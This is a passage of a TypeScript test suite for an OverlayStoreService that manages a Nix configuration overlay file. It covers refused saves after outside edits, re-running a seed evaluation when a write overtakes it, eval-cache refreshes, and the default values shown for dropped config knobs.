    utimesSync(join(dir, 'stack.local.nix'), later, later);
    overlay.stackConfig();
    await overlay.reseed();

    expect(seedEval.calls).toBeGreaterThan(before);
  });

  it('refuses a save after the overlay is deleted instead of rebuilding the dropped override', async () => {
    const { overlay, dir } = await setupWithRoot();
    const path = join(dir, 'stack.local.nix');
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });

    rmSync(path);
    await expect(overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } })).rejects.toThrow(
      ServiceUnavailableException,
    );
    expect(existsSync(path)).toBe(false);

    await overlay.reseed();
    await overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } });
    expect(readFileSync(path, 'utf8')).not.toContain('LOG_LEVEL');
  });

  it('refuses a save after a foreign edit, leaving stack.local.nix byte-unchanged', async () => {
    const { overlay, dir } = await setupWithRoot();
    const path = join(dir, 'stack.local.nix');
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });

    const later = new Date(Date.now() + 60_000);
    writeFileSync(path, '{ }\n');
    utimesSync(path, later, later);
    const before = readFileSync(path);

    await expect(overlay.setStackConfig({ entries: { 'telemetry.enable': 'true' } })).rejects.toThrow(
      ServiceUnavailableException,
    );
    expect(readFileSync(path).equals(before)).toBe(true);
  });

  it('leaves the mirror alone while the file is still the one it wrote', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { 'stackDefaults.hub.LOG_LEVEL': 'warn' } });
    overlay.configTree();
    await overlay.reseed();
    const before = seedEval.calls;

    overlay.stackConfig();
    overlay.configTree();
    overlay.stackConfig();

    expect(seedEval.calls).toBe(before);
  });
});

describe('OverlayStoreService — a write that lands while the seed eval runs', () => {
  const LOG_LEVEL = 'stackDefaults.hub.LOG_LEVEL';
  const hubEval = (level: string, extra: Record<string, unknown> = {}): string =>
    evalSeedJson({ stackOverrides: { hub: { LOG_LEVEL: level } }, ...extra });
  const duringNextSeed = (write: () => void): void => {
    seedEval.onSeed = () => {
      seedEval.onSeed = null;
      write();
    };
  };
  const edgeZones = { zones: [{ name: 'edge', index: 1, bridges: 1 }], nodeZones: {} };
  const REFRESH = '--refresh-eval-cache';
  const refreshedEvals = (from: number): { seed: boolean[]; envPins: boolean[] } => {
    const calls = seedEval.args.slice(from);
    const flags = (seed: boolean) =>
      calls.filter((args) => args.includes('stackOverrides') === seed).map((args) => args.includes(REFRESH));
    return { seed: flags(true), envPins: flags(false) };
  };

  it('keeps a knob saved during the eval instead of adopting the value the eval read before it', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: 'info' } });
    seedEval.stdout = hubEval('info');
    let save: Promise<unknown> = Promise.resolve();
    duringNextSeed(() => {
      save = overlay.setStackConfig({ entries: { [LOG_LEVEL]: 'warn' } });
      seedEval.stdout = hubEval('warn');
    });

    await overlay.reseed();
    await save;

    expect(overlay.stackConfig().values.hub).toEqual({ LOG_LEVEL: 'warn' });
    const before = seedEval.seeds;
    overlay.stackConfig();
    await overlay.reseed();
    expect(overlay.stackConfig().values.hub).toEqual({ LOG_LEVEL: 'warn' });
    expect(seedEval.seeds).toBe(before + 1);
  });

  it('runs the eval again after a zone write overtakes it and adopts the second result', async () => {
    const { overlay } = await setupWithRoot();
    const before = seedEval.seeds;
    duringNextSeed(() => {
      overlay.setZonesConfig(edgeZones);
      seedEval.stdout = evalSeedJson({ fleet: { zones: { edge: { index: 1, bridges: 1 } } }, labZoneCapacity: 7 });
    });

    await overlay.reseed();

    expect(seedEval.seeds).toBe(before + 2);
    expect(overlay.zonesMeta()).toEqual(edgeZones.zones);
    expect(overlay.zoneCapacity()).toBe(7);
  });

  it('runs the eval again after the file is edited by hand during it', async () => {
    const { overlay, dir } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: 'info' } });
    seedEval.stdout = hubEval('info');
    const before = seedEval.seeds;
    duringNextSeed(() => {
      const later = new Date(Date.now() + 60_000);
      utimesSync(join(dir, 'stack.local.nix'), later, later);
      seedEval.stdout = hubEval('error');
    });

    await overlay.reseed();

    expect(seedEval.seeds).toBe(before + 2);
    expect(overlay.stackConfig().values.hub).toEqual({ LOG_LEVEL: 'error' });
  });

  it('runs the eval once when no write lands during it', async () => {
    const { overlay } = await setupWithRoot();
    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: 'warn' } });
    seedEval.stdout = hubEval('warn');
    const before = seedEval.seeds;

    await overlay.reseed();

    expect(seedEval.seeds).toBe(before + 1);
    expect(overlay.stackConfig().values.hub).toEqual({ LOG_LEVEL: 'warn' });
  });

  it('stops after three overtaken evals, keeps the written mirror and leaves the next tree read to reseed', async () => {
    const { overlay } = await setupWithRoot();
    const warn = vi.spyOn(Logger.prototype, 'warn').mockImplementation(() => undefined);
    const before = seedEval.seeds;
    seedEval.onSeed = () => overlay.setZonesConfig(edgeZones);

    await overlay.reseed();

    expect(seedEval.seeds).toBe(before + 3);
    expect(overlay.zonesMeta()).toEqual(edgeZones.zones);
    expect(overlay.isSeeded()).toBe(true);
    expect(warn.mock.calls.filter(([message]) => String(message).includes('overtook'))).toHaveLength(1);

    seedEval.onSeed = null;
    overlay.configTree();
    await overlay.reseed();
    expect(seedEval.seeds).toBe(before + 4);
    warn.mockRestore();
  });

  it('refreshes the eval cache on the retry after an overtaken eval, not on the first attempt', async () => {
    const { overlay } = await setupWithRoot();
    const from = seedEval.args.length;
    duringNextSeed(() => overlay.setZonesConfig(edgeZones));

    await overlay.reseed();

    expect(refreshedEvals(from)).toEqual({ seed: [false, true], envPins: [false, false] });
    expect(seedEval.args[seedEval.args.length - 2].slice(0, 2)).toEqual([REFRESH, 'eval']);
  });

  it('leaves the eval cache alone on the seed after a refreshed eval is adopted', async () => {
    const { overlay } = await setupWithRoot();
    duringNextSeed(() => overlay.setZonesConfig(edgeZones));
    await overlay.reseed();
    const from = seedEval.args.length;

    await overlay.reseed();

    expect(refreshedEvals(from).seed).toEqual([false]);
  });

  it('refreshes the eval cache on the first seed after three overtaken evals, then stops', async () => {
    const { overlay } = await setupWithRoot();
    const warn = vi.spyOn(Logger.prototype, 'warn').mockImplementation(() => undefined);
    seedEval.onSeed = () => overlay.setZonesConfig(edgeZones);
    await overlay.reseed();
    seedEval.onSeed = null;
    const from = seedEval.args.length;

    await overlay.reseed();
    await overlay.reseed();

    expect(refreshedEvals(from).seed).toEqual([true, false]);
    warn.mockRestore();
  });
});

describe('OverlayStoreService.configTree — a knob dropped since the seed', () => {
  const LOG_LEVEL = 'stackDefaults.hub.LOG_LEVEL';
  const VRRP = 'vrrpSim.enable';
  const seeded = (
    over: {
      values?: Record<string, string>;
      provenance?: typeof KNOB_PROVENANCE;
      catalog?: typeof KNOB_CATALOG;
    } = {},
  ): string =>
    evalSeedJson({
      stackOverrides: { hub: { LOG_LEVEL: 'info' } },
      configModel: {
        catalog: over.catalog ?? KNOB_CATALOG,
        provenance: over.provenance ?? [
          ...KNOB_PROVENANCE,
          { path: VRRP, files: ['devenv/stack.local.nix'], perKey: {} },
        ],
        values: KNOB_VALUES.map((v) => {
          const value = { [LOG_LEVEL]: 'info', [VRRP]: 'true', ...over.values }[v.path];
          return value === undefined ? v : { path: v.path, value };
        }),
      },
    });
  const read = (overlay: OverlayStoreService, path: string) => {
    const entry = overlay.configTree().entries.find((e) => e.path === path);
    return { value: entry?.value, overridden: entry?.overridden };
  };
  const setup = async (stdout = seeded()) => {
    seedEval.stdout = stdout;
    return setupWithRoot();
  };

  it('reads a dropped env knob as its default on the first tree read', async () => {
    const { overlay } = await setup();
    expect(read(overlay, LOG_LEVEL)).toEqual({ value: 'info', overridden: true });

    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: null } });

    expect(read(overlay, LOG_LEVEL)).toEqual({ value: 'debug', overridden: false });
  });

  it('reads a dropped option as its default on the first tree read', async () => {
    const { overlay } = await setup();

    await overlay.setStackConfig({ entries: { [VRRP]: null } });

    expect(read(overlay, VRRP)).toEqual({ value: 'false', overridden: false });
  });

  it('reports no difference to a scenario verify that wanted the knob dropped', async () => {
    const { overlay } = await setup();
    const writer = new KnobWriter(new OverlayKnobPort(overlay));

    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: null } });

    expect(writer.verify('knobs', { [LOG_LEVEL]: null })).toEqual([]);
    expect(writer.verify('knobs', { [LOG_LEVEL]: 'info' })).toHaveLength(1);
  });

  it('keeps the last eval value when another file also overrides the dropped knob', async () => {
    const provenance = KNOB_PROVENANCE.map((p) =>
      p.path === 'stackOverrides.hub'
        ? { ...p, perKey: { LOG_LEVEL: ['devenv/stack.local.nix', 'devenv.local.nix'] } }
        : p,
    );
    const { overlay } = await setup(seeded({ provenance }));

    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: null } });

    expect(read(overlay, LOG_LEVEL)).toEqual({ value: 'info', overridden: true });
  });

  it('reads a dropped knob as its default when the overlay line is recorded under an alias of the knob', async () => {
    const catalog = KNOB_CATALOG.map((k) => (k.path === LOG_LEVEL ? { ...k, alias: ['VITE_LOG_LEVEL'] } : k));
    const perKey = { LOG_LEVEL: [], VITE_LOG_LEVEL: ['devenv/stack.local.nix'] };
    const provenance = KNOB_PROVENANCE.map((p) => (p.path === 'stackOverrides.hub' ? { ...p, perKey } : p));
    const { overlay } = await setup(seeded({ catalog, provenance }));

    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: null } });

    expect(read(overlay, LOG_LEVEL)).toEqual({ value: 'debug', overridden: false });
  });

  it('shows a set made after the drop at once', async () => {
    const { overlay } = await setup();
    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: null } });

    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: 'warn' } });

    expect(read(overlay, LOG_LEVEL)).toEqual({ value: 'warn', overridden: true });
  });

  it('serves the value the next seed reads in place of the default', async () => {
    const { overlay } = await setup();
    await overlay.setStackConfig({ entries: { [LOG_LEVEL]: null } });
    seedEval.stdout = evalSeedJson({
      configModel: {
        catalog: KNOB_CATALOG,
        provenance: KNOB_PROVENANCE,
        values: KNOB_VALUES.map((v) => (v.path === LOG_LEVEL ? { path: LOG_LEVEL, value: 'error' } : v)),
      },
    });

    await overlay.reseed();

    expect(read(overlay, LOG_LEVEL)).toEqual({ value: 'error', overridden: true });
  });
});
